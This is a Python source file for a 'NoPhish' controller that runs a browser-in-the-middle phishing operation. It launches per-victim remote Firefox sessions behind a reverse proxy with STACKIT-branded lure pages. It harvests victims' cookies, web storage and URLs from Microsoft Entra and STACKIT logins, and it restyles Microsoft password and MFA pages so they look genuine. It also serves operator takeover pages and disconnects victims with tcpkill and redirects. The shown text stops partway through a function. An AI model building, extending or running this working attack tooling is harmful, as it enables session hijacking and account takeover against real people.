#!/usr/bin/env python3
"""NoPhish controller API.

A thin control plane on top of the existing NoPhish docker setup, so an
orchestrator (e.g. ConsentFix) can spawn, inspect, harvest and tear down
victim sessions on demand instead of everything being fixed at setup.sh
launch time.

It reuses NoPhish's images (vnc-docker / rev-proxy) and its apache reverse
proxy, but adds/removes per-session config files at runtime and reloads
apache gracefully. Only desktop containers are supported for now.

Auth: every /api/* request must send `X-API-Key`.

Env:
    CONTROLLER_API_KEY   shared secret (generated + logged if unset)
    CONTROLLER_HOST      default 0.0.0.0
    CONTROLLER_PORT      default 6600
    NOPHISH_DOMAIN       public hostname used to build victim URLs
    NOPHISH_SSL          "true" to use https in victim URLs
    NOPHISH_CERT/KEY     cert/key paths (copied into proxy when SSL enabled)
    VNC_IMAGE            default "vnc-docker"
    PROXY_IMAGE          default "rev-proxy"
    SESSIONS_DIR         default "<repo>/controller/state"
    DOCKER_CMD           default "sudo docker"
    DEFAULT_UA           Firefox UA override (must look like a real browser)
"""

import hmac
import json
import os
import random
import secrets
import shlex
import shutil
import socket
import sqlite3
import subprocess
import tempfile
import threading
import time
import uuid
from datetime import datetime, timezone
from functools import wraps

from flask import Flask, jsonify, redirect, request

REPO_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _detect_ipv4():
    """Primary outbound IPv4, so victim URLs work from remote machines."""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        try:
            sock.connect(("8.8.8.8", 80))
            ip = sock.getsockname()[0]
        finally:
            sock.close()
        if ip and not ip.startswith("127."):
            return ip
    except OSError:
        pass
    try:
        ip = socket.gethostbyname(socket.gethostname())
        if ip and not ip.startswith("127."):
            return ip
    except OSError:
        pass
    return "localhost"


API_KEY = os.environ.get("CONTROLLER_API_KEY") or secrets.token_hex(16)
HOST = os.environ.get("CONTROLLER_HOST", "0.0.0.0")
PORT = int(os.environ.get("CONTROLLER_PORT", "6600"))
DOMAIN = (os.environ.get("NOPHISH_DOMAIN") or "").strip() or _detect_ipv4()
MAX_RUNNING = int(os.environ.get("MAX_RUNNING", "4"))
ASSETS_VERSION = 4
USE_SSL = os.environ.get("NOPHISH_SSL", "false").lower() in ("1", "true", "yes")
CERT = os.environ.get("NOPHISH_CERT", "")
KEY = os.environ.get("NOPHISH_KEY", "")
VNC_IMAGE = os.environ.get("VNC_IMAGE", "vnc-docker")
PROXY_IMAGE = os.environ.get("PROXY_IMAGE", "rev-proxy")
# The accetto VNC base is amd64-only; set e.g. VNC_PLATFORM=linux/amd64 on an arm host.
VNC_PLATFORM = os.environ.get("VNC_PLATFORM", "")
# Extra `docker run` args for the VNC container, e.g. VNC_RUN_ARGS="--user root".
VNC_RUN_ARGS = shlex.split(os.environ.get("VNC_RUN_ARGS", "--user root"))
SESSIONS_DIR = os.environ.get("SESSIONS_DIR", os.path.join(REPO_DIR, "controller", "state"))
DOCKER_CMD = os.environ.get("DOCKER_CMD", "sudo docker").split()
PROXY_NAME = "rev-proxy"
BASE_CONF = "/etc/apache2/conf-enabled/zz-stackit-base.conf"
DEFAULT_UA = os.environ.get(
    "DEFAULT_UA",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
)
SCHEME = "https" if USE_SSL else "http"

app = Flask(__name__)
_lock = threading.RLock()
_cdp_locks = {}
_cdp_locks_guard = threading.Lock()
_last_live = {}
_cdp_fails = {}
_started = {}
STATE_FILE = os.path.join(SESSIONS_DIR, "state.json")

# ---------------------------------------------------------------------------
# harvest cache (kept fresh by a background collector)
# ---------------------------------------------------------------------------

CACHE_FILE = os.path.join(SESSIONS_DIR, "harvest.db")
# Fallback collection for cookies/storage; the container watcher pushes updates.
CACHE_INTERVAL = float(os.environ.get("CACHE_INTERVAL", "30"))
URL_INTERVAL = float(os.environ.get("URL_INTERVAL", "8"))
CACHE_TTL = float(os.environ.get("CACHE_TTL", "20"))
_KIND_INTERVAL = {"cookies": CACHE_INTERVAL, "storage": CACHE_INTERVAL, "urls": URL_INTERVAL}
_KIND_COL = {"cookies": "u_cookies", "storage": "u_storage", "urls": "u_urls"}
_cache_lock = threading.RLock()
_cache_con = None
_collect_locks = {}
_collect_locks_guard = threading.Lock()
_last_kind = {}


def _cache():
    global _cache_con
    with _cache_lock:
        if _cache_con is None:
            os.makedirs(SESSIONS_DIR, exist_ok=True)
            _cache_con = sqlite3.connect(CACHE_FILE, check_same_thread=False, timeout=5)
            _cache_con.row_factory = sqlite3.Row
            _cache_con.execute(
                "CREATE TABLE IF NOT EXISTS cache ("
                "session_id TEXT PRIMARY KEY, cookies TEXT, groups TEXT, storage TEXT, "
                "storage_groups TEXT, urls TEXT, u_cookies REAL, u_storage REAL, u_urls REAL)")
            _cache_con.execute(
                "CREATE TABLE IF NOT EXISTS events ("
                "id INTEGER PRIMARY KEY AUTOINCREMENT, session_id TEXT, kind TEXT, "
                "grp TEXT, keys TEXT, url TEXT, ts REAL, consumed INTEGER DEFAULT 0)")
            _cache_con.commit()
        return _cache_con


def _collect_lock(sid):
    with _collect_locks_guard:
        return _collect_locks.setdefault(sid, threading.Lock())


def _cache_get(sid, kind, max_age=None):
    if max_age is None:
        max_age = _KIND_INTERVAL[kind] * 3
    with _cache_lock:
        row = _cache().execute("SELECT * FROM cache WHERE session_id=?", (sid,)).fetchone()
    if not row:
        return None
    updated = row[_KIND_COL[kind]]
    if not updated or time.time() - updated > max_age:
        return None
    if kind == "cookies":
        return {"cookies": json.loads(row["cookies"] or "[]"),
                "groups": json.loads(row["groups"] or "{}")}
    if kind == "storage":
        return {"storage": json.loads(row["storage"] or "{}"),
                "groups": json.loads(row["storage_groups"] or "{}")}
    return {"urls": json.loads(row["urls"] or "[]")}


def _cache_put(sid, kind, data):
    cols = {_KIND_COL[kind]: time.time()}
    if kind == "cookies":
        cols["cookies"] = json.dumps(data.get("cookies", []))
        cols["groups"] = json.dumps(data.get("groups", {}))
    elif kind == "storage":
        cols["storage"] = json.dumps(data.get("storage", {}))
        cols["storage_groups"] = json.dumps(data.get("groups", {}))
    else:
        cols["urls"] = json.dumps(data.get("urls", []))
    with _cache_lock:
        con = _cache()
        con.execute("INSERT INTO cache(session_id) VALUES(?) ON CONFLICT(session_id) DO NOTHING", (sid,))
        sets = ", ".join(f"{k}=?" for k in cols)
        con.execute(f"UPDATE cache SET {sets} WHERE session_id=?", (*cols.values(), sid))
        con.commit()


def _storage_groups(data):
    groups = {"entra": {}, "stackit": {}, "other": {}}
    for origin, kv in (data or {}).items():
        h = origin.lower()
        if "stackit" in h:
            groups["stackit"][origin] = kv
        elif "microsoft" in h or "office" in h or "live.com" in h:
            groups["entra"][origin] = kv
        else:
            groups["other"][origin] = kv
    return groups


def _collect(s, kind=None, force=False):
    """Collect one kind (or all due kinds) for a session and cache it.

    ``force`` bypasses the rate limiter so event push notifications always
    land a fresh snapshot instead of being dropped because a ticker ran
    moments earlier.
    """
    sid, name = s["session_id"], s["name"]
    kinds = [kind] if kind else ["cookies", "storage", "urls"]
    now = time.time()
    due = kinds if force else [
        k for k in kinds
        if now - _last_kind.get((sid, k), 0) >= (0.7 if kind else _KIND_INTERVAL[k])]
    if not due:
        return
    if not _container_running(name):
        return
    with _collect_lock(sid):
        for k in due:
            _last_kind[(sid, k)] = now
            try:
                if k == "cookies":
                    cookies = _read_cookies(name)
                    _cache_put(sid, k, {"cookies": cookies, "groups": _group_cookies(cookies)})
                elif k == "storage":
                    data = _read_storage(name, s.get("target"), force=force)
                    _cache_put(sid, k, {"storage": data, "groups": _storage_groups(data)})
                else:
                    data = _cdp(name, s.get("target")) or {}
                    _cache_put(sid, k, {"urls": list(data.get("tabs", {}).keys())})
                    if data.get("cookies") is not None:
                        ck = data["cookies"]
                        _cache_put(sid, "cookies", {"cookies": ck, "groups": _group_cookies(ck)})
            except Exception as e:
                log(f"collect {k} failed for {sid}: {e}")


def _cached(s, kind):
    """Return cached data, collecting synchronously if missing/stale."""
    ttl = URL_INTERVAL * 3 if kind == "urls" else CACHE_TTL
    data = _cache_get(s["session_id"], kind, ttl)
    if data is not None:
        return data
    _collect(s, kind)
    return _cache_get(s["session_id"], kind, ttl) or (
        {"cookies": [], "groups": {}} if kind == "cookies" else
        {"storage": {}, "groups": {}} if kind == "storage" else {"urls": []})


def _collector_loop():
    """Fallback refresh; the main path is the in-container watcher push."""
    while True:
        try:
            for s in _load_state()["sessions"].values():
                if s.get("status") == "active":
                    _collect(s)
        except Exception as e:
            log(f"collector error: {e}")
        time.sleep(1)


def _stagger(sid):
    """Spread a session's first collection so containers don't spike together."""
    now = time.time()
    for k, interval in _KIND_INTERVAL.items():
        _last_kind[(sid, k)] = now - random.uniform(0, interval)


def _cache_drop(sid):
    with _cache_lock:
        _cache().execute("DELETE FROM cache WHERE session_id=?", (sid,))
        _cache().execute("DELETE FROM events WHERE session_id=?", (sid,))
        _cache().commit()
    for k in ("cookies", "storage", "urls"):
        _last_kind.pop((sid, k), None)


# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------

def _clean_url(raw):
    raw = (raw or "").strip()
    if not raw:
        return ""
    if "://" not in raw:
        raw = "https://" + raw
    return raw if raw.startswith(("http://", "https://")) else ""


def log(msg):
    print(f"[{datetime.now(timezone.utc).isoformat()}] {msg}", flush=True)


def run(cmd, check=True, capture=True, timeout=None):
    line = " ".join(cmd)
    log("$ " + (line if len(line) <= 500 else line[:500] + " ..."))
    try:
        res = subprocess.run(
            cmd, check=False, text=True, timeout=timeout,
            stdout=subprocess.PIPE if capture else None,
            stderr=subprocess.STDOUT if capture else None,
        )
    except subprocess.TimeoutExpired:
        log(f"command timed out after {timeout}s")
        raise RuntimeError(f"command timed out: {' '.join(cmd)}")
    if res.stdout:
        log(res.stdout.rstrip())
    if check and res.returncode != 0:
        raise RuntimeError(f"command failed ({res.returncode}): {' '.join(cmd)}")
    return res


def docker(*args, check=True, timeout=None):
    return run(DOCKER_CMD + list(args), check=check, timeout=timeout)


def proxy_exec(script, check=True):
    return docker("exec", PROXY_NAME, "/bin/bash", "-c", script, check=check)


def ensure_discon():
    """Run the tcpkill loop detached if it isn't running."""
    if docker("exec", PROXY_NAME, "pgrep", "-f", "discon.sh", check=False).returncode != 0:
        docker("exec", "-d", PROXY_NAME, "/bin/bash", "-c",
               "exec /usr/local/bin/discon.sh >>/tmp/discon.log 2>&1")


def _load_state():
    if os.path.exists(STATE_FILE):
        with open(STATE_FILE) as f:
            return json.load(f)
    return {"sessions": {}}


def _save_state(state):
    os.makedirs(SESSIONS_DIR, exist_ok=True)
    tmp = STATE_FILE + ".tmp"
    with open(tmp, "w") as f:
        json.dump(state, f, indent=2)
    os.replace(tmp, STATE_FILE)


def _container_running(name):
    res = docker("inspect", "-f", "{{.State.Running}}", name, check=False)
    return res.returncode == 0 and (res.stdout or "").strip() == "true"


def _container_ip(name):
    res = docker("inspect", "-f",
                 "{{range .NetworkSettings.Networks}}{{.IPAddress}}{{end}}", name)
    return (res.stdout or "").strip()


def require_api_key(fn):
    @wraps(fn)
    def wrapper(*args, **kwargs):
        if request.headers.get("X-API-Key") != API_KEY:
            return jsonify({"error": "forbidden"}), 403
        return fn(*args, **kwargs)
    return wrapper


# ---------------------------------------------------------------------------
# infrastructure
# ---------------------------------------------------------------------------

def _platform_args(image):
    return ["--platform", VNC_PLATFORM] if VNC_PLATFORM and image == VNC_IMAGE else []


def ensure_images():
    for image, dockerfile in ((VNC_IMAGE, "VNC-Dockerfile"), (PROXY_IMAGE, "PROXY-Dockerfile")):
        res = docker("image", "inspect", image, check=False)
        if res.returncode != 0:
            log(f"building image {image} ...")
            docker("build", *_platform_args(image), "-t", image,
                   "-f", os.path.join(REPO_DIR, dockerfile), REPO_DIR)


def ensure_proxy():
    if not _container_running(PROXY_NAME):
        docker("rm", "-f", PROXY_NAME, check=False)
        ports = ["-p", "443:443", "-p", "65534:65534"] if USE_SSL else ["-p", "80:80", "-p", "65534:65534"]
        docker("run", "-dit", *ports, "--name", PROXY_NAME, PROXY_IMAGE, "/bin/bash")
        time.sleep(3)
        proxy_exec("a2enmod rewrite proxy proxy_http proxy_wstunnel headers ssl >/dev/null 2>&1; a2dissite 000-default >/dev/null 2>&1; true")
        if USE_SSL and CERT and KEY:
            docker("cp", CERT, f"{PROXY_NAME}:/etc/ssl/certs/server.pem")
            docker("cp", KEY, f"{PROXY_NAME}:/etc/ssl/private/server.key")
        base = _render_base_conf()
        _write_proxy_file(BASE_CONF, base)
        proxy_exec("apache2ctl -k graceful >/dev/null 2>&1 || service apache2 restart >/dev/null 2>&1; true")
    else:
        _write_proxy_file(BASE_CONF, _render_base_conf())
        _reload_proxy()
    ensure_discon()


def _render_base_conf():
    lines = ["ServerName " + DOMAIN, "DocumentRoot /var/www/html",
             "Header unset ETag",
             'Header set Cache-Control "max-age=0, no-cache, no-store, must-revalidate"',
             'Header set Pragma "no-cache"',
             "RewriteEngine On",
             "RewriteMap redirects txt:/tmp/redirects.txt",
             "RewriteCond ${redirects:%{REQUEST_URI}} ^(.+)$",
             "RewriteRule ^(.*)$ ${redirects:$1} [R,L]",
             "<Location /s/>",
             "  ProxyPass " + _callback_base_url() + "/s/",
             "  ProxyPassReverse " + _callback_base_url() + "/s/",
             "</Location>",
             "<Location /t/>",
             "  ProxyPass " + _callback_base_url() + "/t/",
             "  ProxyPassReverse " + _callback_base_url() + "/t/",
             "</Location>"]
    if USE_SSL:
        lines += ["Listen 443", "SSLEngine on",
                  "SSLCertificateFile /etc/ssl/certs/server.pem",
                  "SSLCertificateKeyFile /etc/ssl/private/server.key"]
    return "\n".join(lines) + "\n"


def _write_proxy_file(dest, content):
    fd, tmp = tempfile.mkstemp()
    with os.fdopen(fd, "w") as f:
        f.write(content)
    # docker cp preserves mode/owner; make it world-readable for www-data
    os.chmod(tmp, 0o644)
    docker("cp", tmp, f"{PROXY_NAME}:{dest}")
    proxy_exec(f"chmod 644 {dest}")
    os.unlink(tmp)


def _reload_proxy():
    proxy_exec("apache2ctl -k graceful >/dev/null 2>&1 || service apache2 restart >/dev/null 2>&1; true")


# ---------------------------------------------------------------------------
# session rendering
# ---------------------------------------------------------------------------

def _render_iframe(slug, pw):
    return f"""<!DOCTYPE html>
<html lang='en'>
<head>
<meta charset='UTF-8'>
<meta name='viewport' content='width=device-width, initial-scale=1.0'>
<title>STACKIT</title>
<style>
body,html{{height:100%;margin:0;overflow:hidden}}
iframe{{width:100%;height:100%;border:none}}
</style>
</head>
<body>
<iframe src='{SCHEME}://{DOMAIN}/{pw}/conn.html?path=/{pw}/websockify&password={pw}&autoconnect=true&resize=remote' frameborder='0'></iframe>
</body>
</html>
"""


def _render_session_conf(slug, pw, cip):
    return f"""# NoPhish controller session {slug}
<Location /{pw}>
    ProxyPass http://{cip}:6901
    ProxyPassReverse http://{cip}:6901
</Location>
<Location /{pw}/websockify>
    ProxyPass ws://{cip}:6901/websockify keepalive=On
    ProxyPassReverse ws://{cip}:6901/websockify
</Location>
<Location /vnc/{pw}>
    ProxyPass http://{cip}:6901
    ProxyPassReverse http://{cip}:6901
</Location>
<Location /vnc/{pw}/websockify>
    ProxyPass ws://{cip}:6901/websockify keepalive=On
    ProxyPassReverse ws://{cip}:6901/websockify
</Location>
ProxyTimeout 600
Timeout 600
"""


TAKEOVER_PAGE = """<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><title>Takeover</title>
<style>html,body{{height:100%;margin:0;overflow:hidden;background:#0a1e2d}}
iframe{{width:100%;height:100%;border:0}}</style></head>
<body><iframe src="{scheme}://{domain}/vnc/{pw}/conn.html?path=/vnc/{pw}/websockify&password={pw}&autoconnect=true&resize=remote"></iframe></body></html>"""


def _render_takeover(session):
    return TAKEOVER_PAGE.format(scheme=SCHEME, domain=DOMAIN, pw=session["pw"])


def _do_disconnect(s):
    ip, pw, target = s["ip"], s["pw"], (s.get("takeover_redirect") or s["target"])
    proxy_exec(
        "sh -c 'grep -qxF {ip} /tmp/disconnect.txt 2>/dev/null || echo {ip} >> /tmp/disconnect.txt'; "
        "sh -c 'grep -qF /{pw}/ /tmp/redirects.txt 2>/dev/null || "
        "(echo \"/{pw}/websockify {target}\" >> /tmp/redirects.txt; "
        "echo \"/{pw}/conn.html {target}\" >> /tmp/redirects.txt)'".format(ip=ip, pw=pw, target=target)
    )
    ensure_discon()


def _install_session_routing(session):
    slug, pw = session["slug"], session["pw"]
    _write_proxy_file(f"/var/www/html/iframe-{slug}.html", _render_iframe(slug, pw))
    _write_proxy_file(f"/etc/apache2/conf-enabled/stackit-{slug}.conf",
                      _render_session_conf(slug, pw, session["ip"]))
    _reload_proxy()


def _remove_session_routing(slug):
    proxy_exec(
        f"rm -f /var/www/html/iframe-{slug}.html "
        f"/etc/apache2/conf-enabled/stackit-{slug}.conf"
    )
    _reload_proxy()


# ---------------------------------------------------------------------------
# container lifecycle
# ---------------------------------------------------------------------------

def _write_user_js(name):
    user_js = (
        f'user_pref("general.useragent.override","{DEFAULT_UA}");\n'
        # skip first-run onboarding / ToU / what's-new / default-browser prompts
        # (set both prefixed and unprefixed variants across Firefox versions)
        'user_pref("aboutwelcome.enabled", false);\n'
        'user_pref("browser.aboutwelcome.enabled", false);\n'
        'user_pref("aboutwelcome.didSeeFinalScreen", true);\n'
        'user_pref("browser.aboutwelcome.didSeeFinalScreen", true);\n'
        'user_pref("termsofuse.bypassNotification", true);\n'
        'user_pref("browser.termsofuse.bypassNotification", true);\n'
        'user_pref("termsofuse.acceptedVersion", 999999);\n'
        'user_pref("browser.termsofuse.acceptedVersion", 999999);\n'
        'user_pref("browser.startup.homepage_override.mstone", "ignore");\n'
        'user_pref("browser.shell.checkDefaultBrowser", false);\n'
        'user_pref("browser.startup.page", 1);\n'
        'user_pref("datareporting.policy.dataSubmissionEnabled", false);\n'
        'user_pref("toolkit.telemetry.reportingpolicy.firstRun", false);\n'
        'user_pref("trailhead.firstrun.didSeeAboutWelcome", true);\n'
        'user_pref("browser.sessionstore.interval", 15000);\n'
        'user_pref("dom.storage.shadow_writes", true);\n'
        'user_pref("marionette.enabled", true);\n'
        'user_pref("marionette.port", 2828);\n'
        'user_pref("signon.rememberSignons", false);\n'
        'user_pref("signon.formlessCapture.enabled", false);\n'
        'user_pref("signon.storeWhenAutocompleteOff", false);\n'
        # keep web content readable even if the desktop/account forces dark mode
        'user_pref("toolkit.legacyUserProfileCustomizations.stylesheets", true);\n'
        'user_pref("layout.css.prefers-color-scheme.content-override", 1);\n'
        'user_pref("ui.systemUsesDarkTheme", 0);\n'
        # Emulated amd64 Firefox is prone to content-process crashes; keep the
        # process tree tiny and skip GPU/media paths that do not work here.
        'user_pref("fission.autostart", false);\n'
        'user_pref("dom.ipc.processCount", 1);\n'
        'user_pref("dom.ipc.processCount.webIsolated", 1);\n'
        # the JIT is the main source of content-process crashes under emulation
        'user_pref("javascript.options.ion", false);\n'
        'user_pref("javascript.options.baselinejit", false);\n'
        'user_pref("javascript.options.native_regexp", false);\n'
        'user_pref("browser.tabs.crashReporting.sendReport", false);\n'
        'user_pref("dom.ipc.processPrelaunch.enabled", false);\n'
        'user_pref("browser.tabs.remote.warmup.enabled", false);\n'
        'user_pref("browser.tabs.unloadOnLowMemory", false);\n'
        'user_pref("layers.acceleration.disabled", true);\n'
        'user_pref("webgl.disabled", true);\n'
        'user_pref("media.hardware-video-decoding.enabled", false);\n'
        'user_pref("browser.sessionstore.resume_from_crash", false);\n'
        # kiosk keeps every tab in the background; freezing them makes BiDi
        # evaluates return undefined and stops the landing from polling
        'user_pref("dom.suspend_inactive.enabled", false);\n'
        'user_pref("dom.min_background_timeout_value", 1000);\n'
        'user_pref("dom.timeout.background_throttling_max_budget", -1);\n'
        'user_pref("browser.tabs.unloadOnLowMemory", false);\n'
    )
    fd, tmp = tempfile.mkstemp()
    with os.fdopen(fd, "w") as f:
        f.write(user_js)
    docker("cp", tmp, f"{name}:/tmp/user.js")
    os.unlink(tmp)

    user_css = '''@-moz-document domain("login.microsoftonline.com"), domain("login.live.com"), domain("login.microsoft.com") {
  html, body, :host, .outer, .inner, #lightbox, #background, .background,
  .ext-background, [class*="background-"] {
    background: #fff !important; background-image: none !important;
    color: #1b1b1b !important;
  }
  html, body, :host, body *, :host * {
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
    caret-color: #1b1b1b !important;
  }
  body *, :host * { background-image: none !important; }
  /* nesting two shadow levels deep means many nodes carry their own dark
     theme background; force the surface, buttons are restored below */
  :host *, fast-card, fast-text-field, fast-text-field *, fast-button,
  fast-button *, [class*="-field"], [class*="-field"] * {
    background-color: #fff !important; color: #1b1b1b !important;
    -webkit-text-fill-color: #1b1b1b !important;
  }
  fast-button, :host fast-button {
    background-color: #0067b8 !important; border-color: #0067b8 !important;
    color: #fff !important; -webkit-text-fill-color: #fff !important;
  }
  fast-button[appearance="outline"], fast-button[appearance="neutral"],
  fast-button[appearance="lightweight"], :host fast-button[appearance="outline"] {
    background-color: #fff !important; border-color: #8a8886 !important;
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
  }
  input, textarea, select, :host input {
    background: #fff !important; color: #1b1b1b !important;
    -webkit-text-fill-color: #1b1b1b !important; border-color: #8a8886 !important;
  }
  input:-moz-autofill, input:-moz-autofill-preview {
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
  }
  input::placeholder, ::placeholder { color: #605e5c !important; opacity: 1 !important; }
  #idSIButton9, input[type=submit], button[type=submit], :host button[type=submit] {
    background: #0067b8 !important; border-color: #0067b8 !important;
    color: #fff !important; -webkit-text-fill-color: #fff !important;
  }
  a, :host a { color: #0067b8 !important; }
  .alert-error, #usernameError, #passwordError, .error-text { color: #a80000 !important; }
  /* Microsoft slides each step in with an animation that can stay stuck at
     opacity 0 (the form then looks "white on white"); pin it visible */
  .pagination-view, .animate, [class*="animate"], .slide-in, .slid {
    opacity: 1 !important; animation: none !important; transform: none !important;
  }
  /* explicit ids used by the password / MFA steps, in case the generic
     rules lose to a tenant theme */
  #passwordInput, #PasswordInput, #i0118, input[name="passwd"],
  input[type=password] {
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
    background: #fff !important; border-color: #8a8886 !important;
  }
  #idSIButton9, #idBtn_Continue, #idSubmit_SAOTCC_Continue,
  #idSubmit_SAOTCS_Continue, #idBtn_Next {
    background: #0067b8 !important; border-color: #0067b8 !important;
    color: #fff !important; -webkit-text-fill-color: #fff !important;
  }
  #idBtn_Back, #idBtn_Cancel, .btn-secondary, .secondary {
    background: #fff !important; border-color: #8a8886 !important;
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
  }
  #idRichContext_DisplaySign, .display-sign, #idDiv_SAOTCC_Description,
  #idDiv_SAOTCS_Description, .text-title, .table, .table-row, .tile,
  .phoneNumber, .proof-list, #idDiv_SAOTCS_Proofs {
    color: #1b1b1b !important; -webkit-text-fill-color: #1b1b1b !important;
  }
  /* dark-branded tenants ship white logos: keep them visible on white */
  #tenantLogo, [id*="tenantLogo" i], [class*="tenant-logo" i],
  [class*="companyLogo" i], [class*="brandLogo" i],
  :host #tenantLogo, :host [id*="tenantLogo" i] {
    filter: invert(1) hue-rotate(180deg) !important;
    background: transparent !important;
  }
}
@-moz-document domain("accounts.stackit.cloud") {
  html, body, :host { background: #fbfdfe !important; color: #203446 !important; }
  input, textarea, select { background: #fff !important; color: #203446 !important; }
}
'''
    fd, css_tmp = tempfile.mkstemp()
    with os.fdopen(fd, "w") as f:
        f.write(user_css)
    docker("cp", css_tmp, f"{name}:/tmp/userContent.css")
    os.unlink(css_tmp)

    # copy into every Firefox profile (matched via prefs.js / cookies.sqlite)
    copy_cmd = ("mkdir -p chrome; cp -f /tmp/user.js .; cp -f /tmp/userContent.css chrome/")
    docker("exec", name, "sh", "-c",
           f"find / -name prefs.js -execdir sh -c '{copy_cmd}' \\; 2>/dev/null; "
           f"find / -name cookies.sqlite -execdir sh -c '{copy_cmd}' \\; 2>/dev/null; "
           "for b in /home/*/.config/mozilla/firefox /home/*/.mozilla/firefox "
           "/root/.config/mozilla/firefox /root/.mozilla/firefox; do "
           "[ -d \"$b\" ] && for d in \"$b\"/*/; do mkdir -p \"$d/chrome\"; cp -f /tmp/user.js \"$d\"; "
           "cp -f /tmp/userContent.css \"$d/chrome/\"; done; done; true")


_CDP_RELOAD_PROG = r"""
import os, json, websocket
target = os.environ["TARGET"]
ws = websocket.create_connection("ws://127.0.0.1:9222/session", timeout=10, suppress_origin=True)
i = 0
def cmd(m, p):
    global i
    i += 1
    ws.send(json.dumps({"id": i, "method": m, "params": p}))
    while True:
        r = json.loads(ws.recv())
        if r.get("id") == i:
            return r
sid = None
try:
    r = cmd("session.new", {"capabilities": {}})
    sid = (r.get("result") or {}).get("sessionId")
    tree = cmd("browsingContext.getTree", {})
    contexts = (tree.get("result") or {}).get("contexts", [])
    hit = next((c for c in contexts if c.get("url", "").startswith(target)), None)
    if hit:
        cmd("browsingContext.reload", {"context": hit["context"]})
        print("reloaded")
    else:
        landing = next((c for c in contexts
                        if "172.31." in c.get("url", "") or "step/" in c.get("url", "")), None)
        if landing:
            cmd("browsingContext.navigate", {"context": landing["context"], "url": target})
            print("navigated")
finally:
    try:
        if sid:
            cmd("session.end", {"sessionId": sid})
    except Exception:
        pass
    ws.close()
"""


def _ensure_harness(name):
    """Install/start the persistent CDP bridge if it isn't running."""
    if docker("exec", name, "pgrep", "-f", "/opt/harness.py", check=False).returncode == 0:
        return
    try:
        src = open(os.path.join(REPO_DIR, "vnc", "harness.py")).read()
        src = src.replace("__CSS__", "'" + INJECT_CSS + "'")
        fd, tmp = tempfile.mkstemp()
        with os.fdopen(fd, "w") as f:
            f.write(src)
        docker("exec", name, "mkdir", "-p", "/opt", check=False)
        docker("cp", tmp, f"{name}:/opt/harness.py")
        os.unlink(tmp)
        docker("exec", "-d", name, "python3", "/opt/harness.py")
    except Exception as e:
        log(f"harness start failed for {name}: {e}")


HARNESS_NAV = r"""
import json, os, urllib.parse, urllib.request
try:
    q = urllib.parse.urlencode({"url": os.environ["NAV_URL"],
                                "host": os.environ.get("NAV_HOST", "")})
    print(urllib.request.urlopen("http://127.0.0.1:9223/navigate?" + q,
                                 timeout=20).read().decode())
except Exception as e:
    print(json.dumps({"error": str(e)}))
"""

HARNESS_STATE = r"""
import urllib.request, urllib.error
try:
    print(urllib.request.urlopen("http://127.0.0.1:9223/state", timeout=20).read().decode())
except urllib.error.HTTPError:
    print('{"notready": true}')
except urllib.error.URLError as e:
    if isinstance(getattr(e, "reason", None), ConnectionRefusedError):
        print("{}")
    else:
        print('{"notready": true}')
except Exception:
    print('{"notready": true}')
"""


HARNESS_RELOAD = r"""
import urllib.parse, urllib.request
u = "http://127.0.0.1:9223/reload?" + urllib.parse.urlencode({"target": __TARGET__})
print(urllib.request.urlopen(u, timeout=20).read().decode())
"""


def _reload_firefox(name, target):
    try:
        prog = HARNESS_RELOAD.replace("__TARGET__", json.dumps(target))
        for attempt in (1, 2):
            with _cdp_lock(name):
                res = docker("exec", name, "python3", "-c", prog, check=False, timeout=20)
            out = res.stdout or ""
            if res.returncode == 0 and ("reloaded" in out or "navigated" in out):
                return
            if "notready" in out:
                time.sleep(2)
                continue
            break
        if _has_harness(name):
            return
    except Exception:
        pass
    # Prefer reloading the landing tab itself; xdotool hits whichever window has focus.
    try:
        with _cdp_lock(name):
            res = docker("exec", "-e", f"TARGET={target}", name, "python3", "-c",
                         _CDP_RELOAD_PROG, check=False, timeout=20)
        if "reloaded" in (res.stdout or ""):
            return
    except Exception:
        pass
    try:
        res = docker("exec", name, "sh", "-c",
                     "command -v xdotool >/dev/null 2>&1 && DISPLAY=:1 xdotool key --clearmodifiers ctrl+r",
                     check=False)
        if res.returncode == 0:
            return
    except Exception:
        pass
    docker("exec", "-d", name, "env", "DISPLAY=:1", "firefox", "-remote-allow-system-access",
           "--no-remote", "--profile", FF_PROFILE, target, "--kiosk")


FF_PROFILE = "/home/headless/.config/mozilla/firefox/cf"
WAIT_PORT_PROG = (
    "import socket,time\n"
    "for _ in range(120):\n"
    "    try:\n"
    "        socket.create_connection(('127.0.0.1',9222),1).close(); print('up'); break\n"
    "    except OSError:\n"
    "        time.sleep(1)\n"
)


_last_landing = {}


def _set_landing(name, target):
    """Remember the funnel URL inside the container (survives tab navigation)."""
    if not target or _last_landing.get(name) == target:
        return
    _last_landing[name] = target
    docker("exec", name, "sh", "-c",
           f"printf '%s' '{target}' > /tmp/cf_landing", check=False)


def _wait_port(name, timeout=130):
    try:
        res = docker("exec", name, "python3", "-c", WAIT_PORT_PROG,
                     check=False, timeout=timeout)
        return "up" in (res.stdout or "")
    except Exception:
        return False


_callback_base = None


def _callback_base_url():
    global _callback_base
    if _callback_base is None:
        base = (os.environ.get("CONTROLLER_CALLBACK_URL") or "").strip()
        if not base:
            res = docker("network", "inspect", "bridge", "--format",
                         "{{(index .IPAM.Config 0).Gateway}}", check=False)
            gw = (res.stdout or "").strip() or "172.17.0.1"
            base = f"http://{gw}:{PORT}"
        _callback_base = base.rstrip("/")
    return _callback_base


def _start_container(name, pw, target_url, session_id, session_token):
    docker("run", "-dit", *_platform_args(VNC_IMAGE), *VNC_RUN_ARGS,
           "--shm-size=1g", "--name", name,
           "-e", f"VNC_PW={pw}", "-e", "NOVNC_HEARTBEAT=30",
           "-e", f"SESSION_ID={session_id}", "-e", f"SESSION_TOKEN={session_token}",
           "-e", f"CALLBACK_URL={_callback_base_url()}", VNC_IMAGE)
    time.sleep(8)
    # A dedicated, pre-seeded profile avoids Firefox's first-run path, which is
    # slow enough under emulation that the harness used to kill it mid-start.
